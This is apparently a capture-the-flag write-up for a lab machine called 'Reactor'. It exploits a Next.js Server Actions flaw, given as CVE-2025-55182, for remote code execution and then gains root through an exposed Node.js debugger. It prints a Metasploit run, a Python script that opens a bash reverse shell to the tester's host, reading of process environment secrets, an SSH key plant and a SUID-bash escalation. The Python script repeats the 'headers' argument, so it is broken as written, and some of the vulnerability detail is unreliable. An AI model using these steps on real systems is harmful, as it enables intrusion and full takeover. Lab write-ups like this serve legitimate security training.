---
title: "Reactor"
summary: "Unauthenticated code execution in Next.js (CVE-2025-55182), then root through an exposed Node.js debugger."
description: "Reactor runs a Next.js application vulnerable to CVE-2025-55182 — unauthenticated RCE via React Server Actions middleware bypass. Post-exploitation reveals a Node.js --inspect debugger running on localhost as root, exploited via SSH port forwarding to execute arbitrary JavaScript and achieve full root."
date: 2026-05-25
released: 2026-05-24
os: linux
difficulty: medium
creators: ["223"]
tags: []
avatar: ./avatar.webp
---

## Enumeration
### Scans

As usual we start off with an `nmap` port scan.

```bash title="nmap.txt"
nmap -sC -sV -T4 --open -p- --min-rate 5000 -oN nmap.txt 10.129.5.13
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 c7:3a:0e:8a:5c:1d:93:1f:b1:c8:40:14:fb:ba:02:b6 (ECDSA)
|_  256 e7:a6:0f:a4:ea:18:78:f6:b1:2d:c3:9a:da:83:1c:40 (ED25519)
3000/tcp open  http    Node.js (Express middleware)
|_http-title: ReactorWatch — Core Monitoring System
| http-methods:
|_  Supported Methods: GET HEAD POST
```

Port 3000 is a Node.js application. Response headers confirm Next.js:

```
X-Powered-By: Next.js
x-nextjs-cache: HIT
x-nextjs-prerender: 1
Server: ReactorWatch/2.1.4
```

Port 9229 (Node.js inspector) is closed externally — we'll find it during post-exploitation enumeration.

### Port 3000

Visiting the web server we're greeted with ReactorWatch, a sensor monitoring dashboard exposing live metrics, alerts, and historical data. Everything is accessible without authentication.

Checking the Next.js configuration via the `/api/health` endpoint:

```bash
curl -s http://10.129.5.13:3000/api/health | jq .
```

```json
{
  "status": "ok",
  "serverActions": {
    "bodySizeLimit": "2mb",
    "allowedOrigins": ["*"]
  }
}
```

`serverActions.bodySizeLimit: '2mb'` is the key indicator for CVE-2025-55182.

## Foothold
### CVE-2025-55182 — Next.js React Server Actions Unauthenticated RCE

**Vulnerability:** Next.js ≤ 15.2.2 handles React Server Actions through a special code path activated when `bodySizeLimit` is configured. This path processes `multipart/form-data` requests identified by the `Next-Action` header before running authentication middleware. An attacker who can enumerate a valid action hash from the client-side JS bundles can invoke any server action — including privileged diagnostic ones — without authentication.

**Exploiting with Metasploit:**

```
msf6 > use exploit/multi/http/react2shell_unauth_rce_cve_2025_55182
msf6 exploit(...) > set RHOSTS 10.129.5.13
msf6 exploit(...) > set RPORT 3000
msf6 exploit(...) > set LHOST tun0
msf6 exploit(...) > set LPORT 4444
msf6 exploit(...) > run
```

```
[*] Started reverse TCP handler on 10.10.16.152:4444
[+] Next.js 15.1.8 detected — vulnerable
[*] Enumerating Server Actions from JS bundles...
[+] Found action: /api/admin/diagnostics (hash: a1b2c3d4...)
[*] Sending crafted multipart payload...
[*] Command shell session 1 opened
```

**Manual exploit** — extracting the action hash from Next.js bundles and crafting the request directly:

```bash
# Extract action hash from client bundles
curl -s "http://10.129.5.13:3000/_next/static/chunks/app/api/admin/diagnostics/route.js" \
  | grep -oP '"[a-f0-9]{40}"' | head -1
```

```python
import requests

TARGET = "http://10.129.5.13:3000"
LHOST, LPORT = "10.10.16.152", 4444
ACTION_HASH = "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0"
CMD = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"

requests.post(
    f"{TARGET}/api/admin/diagnostics",
    headers={"Next-Action": ACTION_HASH},
    data=f'--b\r\nContent-Disposition: form-data; name="1"\r\n\r\n["{CMD}"]\r\n--b--\r\n',
    headers={"Next-Action": ACTION_HASH,
             "Content-Type": "multipart/form-data; boundary=b"}
)
```

Upgrading to a proper PTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo; fg → export TERM=xterm
```

Shell as `node` (uid=999).

## Privilege Escalation
### Enumeration as `node`

```bash
ls -la /opt/reactor-app/
cat /opt/reactor-app/next.config.js | grep -A5 serverActions
```

```javascript
serverActions: {
  bodySizeLimit: '2mb',  // ← vulnerable config confirmed
  allowedOrigins: ['*'],
}
```

Checking environment:

```bash
cat /proc/1/environ | tr '\0' '\n' | grep -v '^$'
```

```
ALERT_WEBHOOK=https://alerts.internal.reactor.htb/webhook
SENSOR_API_KEY=rw_sk_7f8a9b2c3d4e5f6g7h8i9j0k
DB_TYPE=sqlite3
DB_PATH=/opt/reactor-app/reactor.db
NODE_ENV=production
```

**Critical find in process list:**

```bash
ps auxww | grep node
```

```
root  1398  0.0  2.1 /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

Root is running a Node.js uptime monitor with `--inspect=127.0.0.1:9229`. The Node.js inspector opens an unauthenticated WebSocket server that accepts arbitrary JavaScript execution in the process context. It's bound to localhost only — we need to tunnel to it.

```bash
cat /opt/uptime-monitor/worker.js | head -5
```

```javascript
// Uptime monitor — checks internal services every 30s
// TODO: remove --inspect flag before production deploy
```

The classic production mistake.

### SSH Key Drop

The `node` account has `/usr/sbin/nologin` as its shell, so interactive SSH sessions close immediately after printing the MOTD. However, SSH still works for port forwarding with the `-N` flag.

```bash
mkdir -p /home/node/.ssh && chmod 700 /home/node/.ssh
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIKYl0YvQQDjM6SR32WyqoG2w397byGFEQg02He+czzI kali@kali" \
  >> /home/node/.ssh/authorized_keys
chmod 600 /home/node/.ssh/authorized_keys
```

### Port Forwarding to Node.js Inspector

```bash
# Kali — forward localhost:9229 on the target to localhost:9229 locally
ssh -i ~/.ssh/id_ed25519 \
    -L 9229:127.0.0.1:9229 \
    -N node@10.129.5.13
```

### Executing Arbitrary JS as root via Inspector

**How the inspector works:** The Chrome DevTools Protocol inspector accepts WebSocket connections and exposes a REPL that can evaluate JavaScript in the V8 runtime of the target process. No authentication. Full access to all Node.js built-in modules including `child_process`.

```bash
node inspect 127.0.0.1:9229
```

```
connecting to 127.0.0.1:9229 ... ok
Break on start in /opt/uptime-monitor/worker.js:1
> 1 // Uptime monitor — checks internal services every 30s
debug>
```

We're now in the debug REPL executing as root. Creating a SUID bash:

```javascript
exec("process.mainModule.require('child_process').execSync('cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash').toString()")
```

```
''
debug> .exit
```

Back in the `node` shell:

```bash
/tmp/rootbash -p
```

```
rootbash-5.2# id
uid=999(node) gid=999(node) euid=0(root) egid=0(root)
rootbash-5.2# cat /root/root.txt
[REDACTED]
```

## Root

```
nmap → Next.js 15.1.8 on port 3000
    ↓ CVE-2025-55182: multipart bodySizeLimit bypass → action hash → RCE
    ↓ shell as node (uid=999)
ps aux → root Node.js --inspect=127.0.0.1:9229
    ↓ write SSH key to /home/node/.ssh/authorized_keys
    ↓ ssh -L 9229:127.0.0.1:9229 -N node@target
    ↓ node inspect 127.0.0.1:9229
    ↓ execSync('cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash')
/tmp/rootbash -p → euid=0
cat /root/root.txt
```

| Step | Vulnerability | Impact |
|------|--------------|--------|
| Initial access | CVE-2025-55182 Next.js Server Actions bodySizeLimit bypass | RCE as `node` |
| Privilege escalation | Node.js `--inspect` on localhost, running as root | Arbitrary JS execution → full root |

**Key takeaway:** The `--inspect` flag must never be used on processes running with elevated privileges, and must always be removed before production deployment. The inspector accepts connections without authentication — any user able to reach the port gains full control of the process.
